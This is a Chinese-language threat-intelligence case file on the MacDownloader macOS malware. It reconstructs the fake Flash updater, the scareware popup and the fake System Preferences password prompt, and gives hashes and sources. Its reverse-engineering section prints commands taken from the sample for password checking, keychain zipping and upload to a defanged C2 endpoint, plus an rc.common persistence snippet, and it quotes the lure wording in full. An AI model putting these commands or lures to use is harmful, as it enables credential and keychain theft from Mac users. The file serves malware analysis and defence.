# [APT] MacDownloader伪装Flash更新与防病毒向导诱导窃取钥匙串凭证

* **攻击类型**：APT 定向鱼叉式网页诱骗（Spearphishing）与假软件更新 / 假防病毒软件向导诱导窃密（Fake Software Updater / Scareware-to-Credential-Prompt），通过仿冒 macOS 系统偏好设置密码框套取管理员登录凭据并窃取系统钥匙串（Keychain）。
* **活跃时间与地区**：`2017-02`（由研究人员 Claudio Guarnieri 与 Collin Anderson 披露，归因于伊朗关联威胁组织 `iKittens`）；主要针对**美国国防工业承包商**（报道点名目标包括 Lockheed Martin、Sierra Nevada Corporation、Raytheon、Boeing 等企业及其实习生群体）以及政府机构、人权活动者与研究机构等定向目标。
* **涉事软件与样本**：
  * **恶意家族**：`OSX/MacDownloader`（又名 `iKitten`）。
  * **伪装载体与仿冒品牌**：网页端伪装航空航天企业 `United Technologies Corporation` 面向实习生的“Special Programs and Courses”页面及故障视频播放器；桌面端应用包 `addone flashplayer.app` 外层使用 `Adobe Flash` 图标与更新向导窗口，内部主程序 `Contents/MacOS/Bitdefender Adware Removal Tool` 菜单栏与资产则仿冒 `Bitdefender Adware Removal Tool`；运行后弹出仿冒 macOS `System Preferences` 的管理员密码授权弹窗。
  * **签名与载荷特征**：未签名 `x86_64` Mach-O 可执行文件（`code_sig.signed = false`，无 entitlements），可被默认 Gatekeeper 拦截，需受害者手动放行或绕过执行。
  * **关联哈希与本地样本**：
    * Malwarebytes 披露 `addone flashplayer.app` 样本 SHA-256：`52efcfe30f96a85c9c068880c20663db64f0e08346e0f3b59c2e5bbcb41ba73c`
    * Objective-See 本地归档 `MacDownloader.zip` 归档包 SHA-256：`6393529ad98ca455cbefae984b2f085a1057256e1b769aae5f8c104df9c14217`；内部解包主载荷 `MacDownloader/addone flashplayer.app/Contents/MacOS/Bitdefender Adware Removal Tool` SHA-256：`7a9cdb9d608b88bd7afce001cb285c2bb2ae76f5027977e8635aa04bd064ffb7`（体积 `290,416` 字节；本地解包字节明文包含上传端点 `hxxp://192[.]168[.]3[.]217/Server[.]php`）
    * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacDownloader_7a9cdb9d608b_MacDownloader.zip` 及解包载荷 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacDownloader_7a9cdb9d608b88bd.bin`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：鱼叉邮件引流至仿冒国防企业钓鱼站，以“视频损坏”诱导下载假 Flash 安装器

* **行为序列与强迫交互**：
  1. 伊朗关联攻击者向美国国防承包商（如 Lockheed Martin、Sierra Nevada Corporation、Raytheon、Boeing 等）人员发送鱼叉式钓鱼邮件，或通过即时通信工具投递特制恶意站点链接。
  2. 受害者打开链接后进入仿冒航空航天公司 `United Technologies Corporation` 的钓鱼页面，页面以面向该公司实习生的“Special Programs and Courses（特别项目与课程）”为主题，并在页面中嵌入一个故意“无法正常播放的损坏视频（broken video）”。
  3. 网页随之提示视频播放需要安装或升级 `Adobe Flash Player`，并提供指向所谓“Flash installer”的下载链接；网站后端根据访客操作系统类型自动分发对应平台的恶意程序（Windows 或 macOS），macOS 端下载得到未签名的应用程序 `addone flashplayer.app`。
* **真实诱骗原话 / 界面文案**：

> **【钓鱼网页主题与插件更新转述话术】**
> * 钓鱼网页以 `"Special Programs and Courses"`（特别项目与课程）名义吸引国防企业实习生，并以损坏视频提示 `"Adobe Flash Player"` 版本过旧，诱导点击下载所需视频播放器插件（`"Flash installer"`）。

#### 阶段 2：运行未签名假 Flash 更新向导，界面暴露“Flash + Bitdefender”双重伪装

* **行为序列与强迫交互**：
  1. 受害者双击运行桌面图标为红色 Adobe Flash `f` 字样的 `addone flashplayer.app`（因程序未签名，需受害者绕过 Gatekeeper 拦截并允许执行）。
  2. 程序启动后立即弹出一个标题为 `Adobe Flash Player` 的图形向导窗口，声称该工具可查找并更新 Mac 上的 Flash Player，并附带警告称浏览器（包括拼写错误的 `Chrime`）可能会自动关闭，提供 `Close` 与蓝色默认按钮 `Update Flash-Player`（若用户点击 `Close`，程序会直接退出而不执行任何操作）。
  3. 值得注意的是，该恶意程序因系攻击者由假防病毒工具仓促改造而来，macOS 顶部系统菜单栏中显示的当前应用名称仍暴露为 `Bitdefender Adware Removal Tool`，与窗口内的 Flash 更新主题自相矛盾。
* **真实诱骗原话 / 界面文案**：

> **【假 Adobe Flash Player 更新向导界面原文（含英文拼写与语法错误）】**
> * 菜单栏应用名：`Bitdefender Adware Removal Tool`
> * 桌面应用名：`addone flashplayer`
> * 窗口标题：`Adobe Flash Player`
> * 主标题：`Install Updates to Adobe Flash Player`（安装 Adobe Flash Player 更新）
> * 副标题：`This tool finds and update flash player from your Mac.`（此工具将从您的 Mac 查找并更新 Flash Player。）
> * 说明正文：`Adobe Flash Player (labeled Shockwave Flash in Internet Explorer and Firefox) is freeware software for using content created on the Adobe Flash platform, including viewing multimedia, executing rich Internet applications, and streaming video and audio.`（Adobe Flash Player——在 Internet Explorer 和 Firefox 中称为 Shockwave Flash——是一款免费软件，用于使用基于 Adobe Flash 平台创建的内容，包括查看多媒体、运行富互联网应用以及流式播放视频和音频。）
> * 黄色感叹号警告：`Any open browser (Safari, Chrime, Firefox) maybe will automatically closed.`（任何已打开的浏览器（Safari、Chrime、Firefox）也许会自动关闭。）
> * 按钮：`Close`（关闭） / `Update Flash-Player`（更新 Flash-Player）

![阶段 2 实景（报告原图）：运行 addone flashplayer 后弹出的假 Adobe Flash Player 更新窗口，顶部菜单栏同时暴露为 Bitdefender Adware Removal Tool（Malwarebytes Labs）](../../../../assets/report_screenshots/p2_cred/www-malwarebytes-com-97f67707a4_840e801a.png)

#### 阶段 3：恐吓弹窗谎称检出恶意软件，顺势弹出仿冒“系统偏好设置”管理员密码框

* **行为序列与强迫交互**：
  1. 受害者点击 `Update Flash-Player` 后，安装向导并未执行任何 Flash 安装操作，而是直接切换并弹出一个标题为 `Warning ...` 的黄色感叹号恐吓对话框，谎称在受害者 macOS 上检测到广告软件 `iWorm v0.681`，并称该文件将在几秒钟内被清理，仅提供单一按钮 `OK` 引导确认。
  2. 受害者点击 `OK` 后，恶意程序（通过 `AuthenticationController`）紧接着弹出一个高仿 macOS 系统认证样式的窗口：左侧显示带钥匙的金色挂锁图标与用户剪影，正文谎称 `System prefrences`（其中 `preferences` 拼写错误为 `prefrences`）请求从当前应用访问，要求输入用户名与密码以允许此操作，甚至在提示语中直接附带括号催促再次输入。
  3. 密码输入框旁预填当前用户名（如 `test`），底部设有 `Cancel` 与蓝色默认按钮 `OK`（若用户在此时点击 `Cancel`，恶意程序同样会直接退出；若输入密码并点击 `OK`，则进入后台 `dscl` 校验与窃密阶段，校验失败则重弹密码框）。
* **真实诱骗原话 / 界面文案**：

> **【恐吓检出威胁弹窗原文】**
> * 窗口标题：`Warning ...`
> * 醒目主标：`WARNING ! Please Attention ...`（警告！请注意……）
> * 恐吓正文：`An adware application found on your MacOS.(iWorm v0.681) This file will be clean in few seconds...`（在您的 MacOS 上发现一个广告软件应用。（iWorm v0.681）该文件将在几秒钟内被清理……）
> * 按钮：`OK`（确定）
>
> **【高仿 macOS 系统管理员密码弹窗原文（含原始拼写错误）】**
> * 提示文案：`System prefrences wants to access from current application. Type your password to allow this. (Please retype again)`（系统偏好设置希望从当前应用程序访问。请输入您的密码以允许此操作。（请重新再次输入））
> * 输入字段：`Name:` / `Password:`
> * 按钮：`Cancel`（取消） / `OK`（确定）

![阶段 3a 实景（报告原图）：点击更新后弹出的假恐吓弹窗，谎称在 macOS 上发现 iWorm v0.681 广告软件（Malwarebytes Labs）](../../../../assets/report_screenshots/p2_cred/www-malwarebytes-com-97f67707a4_d7430a10.png)

![阶段 3b 实景（报告原图）：点击 OK 后弹出的高仿 System Preferences 管理员口令窃取对话框（Malwarebytes Labs）](../../../../assets/report_screenshots/p2_cred/www-malwarebytes-com-97f67707a4_ef7ba797.png)

#### 阶段 4：本地校验管理员口令、收集主机清单与钥匙串打包外传

* **行为序列与强迫交互**：
  1. 受害者在仿冒密码框中输入用户名与管理员登录口令并确认后，恶意程序调用 `dscl . -authonly` 对明文密码进行本地身份校验，并将采集到的系统版本（`OS version`）、Root/管理员用户名与明文密码（`Root Username` / `Root Password`）、`/Applications/` 下已安装应用列表及当前用户正在运行的进程列表（`NSWorkspace runningApplications`）写入临时文件 `/tmp/applist.txt`。
  2. 随后，恶意程序定位并压缩 `/Library/Keychains/` 目录下的全部钥匙串文件（如 `apsd.keychain`、`System.keychain`）至 `/etc/kcbackup.cfg`，连同 `/tmp/applist.txt` 一并经 HTTP 上传至攻击者 C2 服务器；由于攻击者同时掌握了用户的系统登录密码与钥匙串数据库文件，即可在服务端直接解锁提取钥匙串内保存的所有账号凭据。
  3. 样本中还包含尝试通过向 `/etc/rc.common` 追加 `sleep 120 && /etc/.checkdev &` 以实现开机持久化的 `addToStartup:` 方法，但因代码存在缺陷，实际持久化逻辑未能正常工作，程序在完成一次信息收集与外传后即结束运行。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向用户的文字或界面提示。

---


![阶段 1 实景（同家族真实界面参照）：MacDownloader AttentionWindow.xib 黄色三角告警弹窗，提示发现 iWorm v0.681 广告软件威胁并将在数秒内清理，底部为蓝色 OK 按钮](../../../../assets/samples/macos/vendor_lab_macdownloader.png)

![阶段 1 实景初态（本机 macOS 15.8.3 Sequoia 实机交互实拍）：MacDownloader 启动后顶栏暴露 Bitdefender Adware Removal Tool 进程身份而主窗伪装为 Adobe Flash Player 更新器（含 Chrime 拼写错误），点击 Update Flash-Player 触发下阶段告警](../../../../assets/samples/macos/7a9cdb9d608b_sequoia_ai_step1.png)

![阶段 1 实景告警态（本机 macOS 15.8.3 Sequoia 实机交互实拍）：点击更新后弹出 AttentionWindow.nib 黄色感叹号恐吓框，宣称发现 iWorm v0.681 广告软件威胁并仅提供蓝色 OK 按钮推动受害者进入索密窗](../../../../assets/samples/macos/7a9cdb9d608b_sequoia_ai_step2.png)

![阶段 2 实景（同序列真实权限/密码界面参照）：仿 macOS 系统管理员认证弹窗，锁图标旁提示请求更改并要求输入密码以允许此操作，含 User Name 与 Password 输入框及 Cancel/OK 按钮](../../../../assets/samples/macos/ref_lab_objsee_coldroot_daemon_auth.png)

![阶段 2 实景（同序列真实权限/密码界面参照）：输错口令报错重弹窗口参照，System Preferences 窗口配橙色挂锁图标，提示“Incorrect password. Please try again. (4/10)”，下方为蓝色边框密码框与 Continue 按钮](../../../../assets/samples/macos/ref_lab_datadog_syspref_pwd_retry_step2.png)

![阶段 2 实景（本机 macOS 15.8.3 Sequoia 实机交互实拍）：点击 OK 后弹出仿 SecurityAgent 挂锁密码窗 AuthenticationWindow.nib（含 System prefrences 拼写错误与自动预填用户名 analyst），输入 wrong123 回车后清空口令维持阻断](../../../../assets/samples/macos/7a9cdb9d608b_sequoia_ai_step3.png)

![阶段 2 实景退出态（本机 macOS 15.8.3 Sequoia 实机交互实拍）：按 Esc 结束认证窗后弹出伪造更新完成通知框「Congratulation ! Flash player has been updated successfully」掩饰恶意行为](../../../../assets/samples/macos/7a9cdb9d608b_sequoia_ai_step4.png)

### 真实样本静态逆向与代码对抗特征

依据 Objective-See 对 `MacDownloader` 的逆向分析以及本地归档实样 `Bitdefender_Adware_Removal_Tool`（`SHA-256: 7a9cdb9d608b88bd7afce001cb285c2bb2ae76f5027977e8635aa04bd064ffb7`，290,416 字节未签名 64 位 Mach-O，魔数 `cffaedfe`）的字节级实证，样本具备以下核心代码实现：

1. **AppKit 原生界面与核心控制类（`AuthenticationController`）**：
   * 二进制中静态引用 `_OBJC_CLASS_$_NSAlert` 与 `_OBJC_CLASS_$_NSAppleScript`，`AuthenticationController` 类实现以下核心方法负责环境侦察、凭据捕获、钥匙串定位与数据外传：
     * `-[AuthenticationController getLocalIPAddress]`
     * `-[AuthenticationController getRunningProcessList]`（调用 `[[NSWorkspace sharedWorkspace] runningApplications]`）
     * `-[AuthenticationController getInstalledApplicationsList]`
     * `-[AuthenticationController getKeychainsFilePath]`
     * `-[AuthenticationController saveSystemInfoTo:withRootUserName:andRootPassword:]`
     * `-[AuthenticationController SendCollectedDataTo:withThisTargetId:]`（内部调用 `[CUtils hasInternet:]` 与 `[CUtils uploadFile:ToServer:withTargetId:]`）

2. **管理员密码实时本地验真（`dscl`）与 `osascript` 脚本外传**：
   * 本地实样明文包含通过 `dscl` 校验口令正确性的命令行模板：
     ```bash
     dscl . -authonly %@ %@|grep failed; then echo no; else echo ok;fi;
     ```
   * 验密通过后，程序打包 `/Library/Keychains/` 目录为压缩归档，并经 `osascript` 的 `do shell script` 拼接 `curl --data @-` 表单上传钥匙串压缩包：
     ```bash
     zip -rj /etc/kcbackup.cfg /Library/Keychains/
     ```
   * 本地实样字节中明文保留的 HTTP 上传表单格式与端点为：`p1=val1&dir=%@&filename=SKeychain.zip&data=%@`，上传目标地址为 `hxxp://192[.]168[.]3[.]217/Server[.]php`。

3. **存在缺陷的 `/etc/rc.common` 持久化尝试（`-[AppDelegate addToStartup:]`）**：
   * 样本试图借传统 BSD 启动脚本 `/etc/rc.common` 插入后台执行指令（指向 `/etc/.checkdev`），但由于参数格式化与前置释放逻辑缺陷导致实际未生效：
     ```objectivec
     var_20 = [NSString stringWithFormat:@"if cat /etc/rc.common | grep %@; then sleep 1; else echo 'sleep %d && %@ &' >> /etc/rc.common; fi ", rax, 0x78, 0x0];
     [[[CUtils ExecuteBash:var_20] retain] release];
     ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [MacDownloader malware targeting defense industry - Malwarebytes Labs](https://www.malwarebytes.com/blog/news/2017/02/macdownloader-malware-targeting-defense-industry)
  * [Mac Malware of 2017 - Objective-See](https://objective-see.org/blog/blog_0x25.html)
* **真实下载样本**：
  * **主载荷 SHA-256**：`7a9cdb9d608b88bd7afce001cb285c2bb2ae76f5027977e8635aa04bd064ffb7`（归档包 `MacDownloader.zip` SHA-256：`6393529ad98ca455cbefae984b2f085a1057256e1b769aae5f8c104df9c14217`；来源：Objective-See 公开恶意软件库）
  * **本地样本总库归档路径**：
    * 原始归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacDownloader_7a9cdb9d608b_MacDownloader.zip`
    * 解包主载荷：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacDownloader_7a9cdb9d608b88bd.bin`
* 无新增独立网页报告（本档案基于本地样本静态逆向与事件档案 `[APT] MacDownloader伪装Flash更新与防病毒向导诱导窃取钥匙串凭证` 整理）。
* 来源池：`ObjectiveSee_Local`（原始归档 `MacDownloader.zip`，包内路径 `MacDownloader/addone flashplayer.app/Contents/MacOS/Bitdefender Adware Removal Tool`）
* 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacDownloader_7a9cdb9d608b_MacDownloader.zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacDownloader_7a9cdb9d608b88bd.bin`
